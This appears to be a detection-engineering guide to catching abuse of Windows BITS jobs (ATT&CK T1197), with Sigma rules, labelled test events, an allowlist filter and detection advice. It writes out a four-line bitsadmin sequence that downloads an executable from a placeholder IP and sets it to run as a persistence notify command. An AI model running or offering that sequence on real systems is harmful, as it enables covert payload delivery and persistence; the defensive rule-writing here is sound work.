---
icon: hunt
title: BITS jobs
description: Catch Background Intelligent Transfer Service jobs created by anything other than your known updaters, whichever tool created them.
badges: ["bits-client", "T1197", "filters"]
attack: ["T1197"]
---

> [!TIP] Do this
> 1. Collect the `Microsoft-Windows-Bits-Client/Operational` log and alert on event 3 from any `processPath` outside a short allowlist.
> 2. Keep that allowlist in a [filter file](/docs/pipelines/filters) with full paths, built from a week of your own event 3 data.
> 3. Treat any `bitsadmin /SetNotifyCmdLine` as high severity, whatever program it names.

## Downloads that outlive the process

The Background Intelligent Transfer Service (BITS) is the Windows service that Windows Update, Edge, Chrome and Office use to download files in the background. An operator likes it for two reasons. The download is made by `svchost.exe` on behalf of the requester, so a proxy log shows Microsoft's BITS user agent from a system service instead of a loader. And a job survives reboots and keeps retrying, so with `/SetNotifyCmdLine` it becomes a persistence mechanism that runs a program each time the job completes or fails.

The obvious rules look for `bitsadmin.exe /transfer` in process creation, which catches the copy-paste version and nothing else. `Start-BitsTransfer` in PowerShell creates the job without `bitsadmin`, and an implant can call the BITS COM interfaces from its own process, which leaves no interesting command line anywhere. The BITS client log records the job whichever way it was made.

| Event | Fields | Tells you |
| --- | --- | --- |
| 3 | `jobTitle`, `jobOwner`, `processPath` | A job was created, and by which program |
| 59, 60 | `url`, `name` | A transfer started or stopped |
| 16403 | `RemoteName`, `LocalName` | The URL and the file it was saved to |

SigmaHQ splits these into several rules, such as [New BITS Job Created Via Bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_bitsadmin.yml), [New BITS Job Created Via PowerShell](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_powershell.yml) and [BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml).

## Common rule failures

This rule follows SigmaHQ's `bitsadmin` rule, and the events are one of each way to create a job.

```sigma live targets="splunk,esql@ecs_windows" focus="6-8"
title: BITS job created by an unexpected process
logsource:
  product: windows
  service: bits-client
detection:
  selection:
    EventID: 3
    processPath|endswith: '\bitsadmin.exe'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An operator downloads a payload with bitsadmin", "EventID": 3, "jobTitle": "upd", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\bitsadmin.exe"},
  {"_expect": true, "_note": "A loader downloads its second stage with Start-BitsTransfer", "EventID": 3, "jobTitle": "BITS Transfer", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
  {"_expect": true, "_note": "An implant in AppData creates a job through the COM interface", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Users\\alice\\AppData\\Roaming\\EdgeCore\\msedgeupd.exe"},
  {"_expect": false, "_note": "Windows Update downloads a cumulative update", "EventID": 3, "jobTitle": "Windows Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Windows\\System32\\svchost.exe"},
  {"_expect": false, "_note": "Google Update downloads a new Chrome build", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe"}
]
```

Only the `bitsadmin` job alerts. You could keep adding `powershell.exe` and `pwsh.exe`, as SigmaHQ's PowerShell rule does, but the implant can pick any name it likes. Before reading on, try to turn the rule around so it alerts on every job except those from the programs you expect.

## How to fix it

The set of programs that create BITS jobs on a managed workstation is small and changes slowly, so an allowlist holds up far better than a list of bad tools. The rule now matches every event 3, and the filter below names the known clients by their full path, which a standard user can't write to. The last event is the same implant renamed to `GoogleUpdate.exe`, which still alerts because it runs from `AppData`.

```sigma live targets="splunk,esql@ecs_windows" focus="7-8"
title: BITS job created by an unexpected process
id: 3e8a1f64-7c2b-4d95-b0a3-9f1e6d2c5a77
logsource:
  product: windows
  service: bits-client
detection:
  selection:
    EventID: 3
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An operator downloads a payload with bitsadmin", "EventID": 3, "jobTitle": "upd", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\bitsadmin.exe"},
  {"_expect": true, "_note": "A loader downloads its second stage with Start-BitsTransfer", "EventID": 3, "jobTitle": "BITS Transfer", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
  {"_expect": true, "_note": "An implant in AppData creates a job through the COM interface", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Users\\alice\\AppData\\Roaming\\EdgeCore\\msedgeupd.exe"},
  {"_expect": false, "_note": "Windows Update downloads a cumulative update", "EventID": 3, "jobTitle": "Windows Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Windows\\System32\\svchost.exe"},
  {"_expect": false, "_note": "Google Update downloads a new Chrome build", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe"},
  {"_expect": false, "_note": "The Edge updater checks for a new browser build", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe"},
  {"_expect": true, "_note": "The implant renames itself GoogleUpdate.exe but still runs from AppData", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Users\\alice\\AppData\\Local\\Google\\Update\\GoogleUpdate.exe"}
]
```
```yaml filter focus="8-12"
title: Known BITS clients on Contoso workstations
logsource:
  product: windows
  service: bits-client
filter:
  rules:
    - 3e8a1f64-7c2b-4d95-b0a3-9f1e6d2c5a77 # BITS job created by an unexpected process
  selection:
    processPath:
      - 'C:\Windows\System32\svchost.exe'
      - 'C:\Program Files (x86)\Google\Update\GoogleUpdate.exe'
      - 'C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe'
  condition: not selection
```

To build the list for your own fleet, count event 3 by `processPath` over a week and read every path outside `C:\Windows` and `C:\Program Files` before you trust it. Per-user installs of Chrome, Teams and OneDrive put their updaters in `AppData`, so on some fleets you'll need a tighter per-product filter, the way [Run keys](/docs/deeper/run-keys) handles Spotify.

## Jobs that run a program

`/SetNotifyCmdLine` is the persistence half of the technique. The operator creates a job, adds a file, sets the notify command to their payload and resumes it, and BITS runs that command when the transfer finishes or fails, with retries that carry on across reboots.

```bat
bitsadmin /create upd
bitsadmin /addfile upd http://203.0.113.7/p.exe C:\Users\Public\p.exe
bitsadmin /SetNotifyCmdLine upd C:\Users\Public\p.exe NULL
bitsadmin /resume upd
```

SigmaHQ's [Monitoring For Persistence Via BITS](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_potential_persistence.yml) only fires when the notify command names `cmd.exe`, `%COMSPEC%` or `regsvr32.exe`, so the `/SetNotifyCmdLine` line above passes it and only the `/addfile` line, with its URL, alerts. You're better off dropping that second condition and alerting on `/SetNotifyCmdLine` alone at high severity, as a software deployment has no reason to run it through `bitsadmin`, and each false positive costs one look at a job list. The COM route sets the same property with no command line at all, so during a response, also run `bitsadmin /list /allusers /verbose` on the host and read the notification command line of every job it lists.

## Catching the notify payload

Whichever way the notify command was set, BITS starts it from its own service host, `svchost.exe -k netsvcs -p -s BITS`, so the payload shows up as a child of that process. Elastic's [Persistence via BITS Job Notify Cmdline](https://github.com/elastic/detection-rules/blob/main/rules/windows/persistence_via_bits_job_notify_command.toml) is built on that parent, and it catches the COM route that leaves no `bitsadmin` command line. The only children Elastic excludes are the Windows Error Reporting binaries and the DirectX database updater.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="6-16"
title: Program started by a BITS job notification
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith: '\svchost.exe'
    ParentCommandLine|contains: 'BITS'
  filter_main_wer:
    Image:
      - 'C:\Windows\System32\WerFault.exe'
      - 'C:\Windows\System32\WerFaultSecure.exe'
      - 'C:\Windows\System32\wermgr.exe'
      - 'C:\Windows\System32\directxdatabaseupdater.exe'
  condition: selection and not filter_main_wer
level: high
```
```json events
[
  {"_expect": true, "_note": "BITS runs the operator's payload when the job completes", "Image": "C:\\Users\\Public\\p.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "ParentCommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s BITS", "CommandLine": "C:\\Users\\Public\\p.exe"},
  {"_expect": false, "_note": "The BITS service host reports a crash", "Image": "C:\\Windows\\System32\\WerFault.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "ParentCommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s BITS", "CommandLine": "C:\\Windows\\System32\\WerFault.exe -u -p 1840 -s 512"},
  {"_expect": false, "_note": "The Schedule service starts a task", "Image": "C:\\Windows\\System32\\taskhostw.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "ParentCommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s Schedule", "CommandLine": "taskhostw.exe"}
]
```

Where Windows runs BITS inside a shared `netsvcs` host instead of its own, the parent command line carries no `-s BITS`. On those hosts this rule sees nothing, and the job list from `bitsadmin /list /allusers /verbose` is the fallback.

## Severity and noise

The job rule belongs at medium on workstations, where the allowlist stays short. Servers that pull their own updates produce a noisier client list, and an [egress rule](/docs/deeper/egress) does more there. A program started by a BITS notification and `/SetNotifyCmdLine` on a command line both deserve high severity, since neither appears in a normal software rollout.

## References

- [SigmaHQ: New BITS Job Created Via Bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_bitsadmin.yml)
- [SigmaHQ: New BITS Job Created Via PowerShell](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_powershell.yml)
- [SigmaHQ: BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml)
- [SigmaHQ: Monitoring For Persistence Via BITS](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_potential_persistence.yml)
- [Elastic: Persistence via BITS Job Notify Cmdline](https://github.com/elastic/detection-rules/blob/main/rules/windows/persistence_via_bits_job_notify_command.toml)
- [Microsoft: bitsadmin setnotifycmdline](https://github.com/MicrosoftDocs/windowsserverdocs/blob/main/WindowsServerDocs/administration/windows-commands/bitsadmin-setnotifycmdline.md)
- [ATT&CK T1197: BITS Jobs](https://attack.mitre.org/techniques/T1197/)
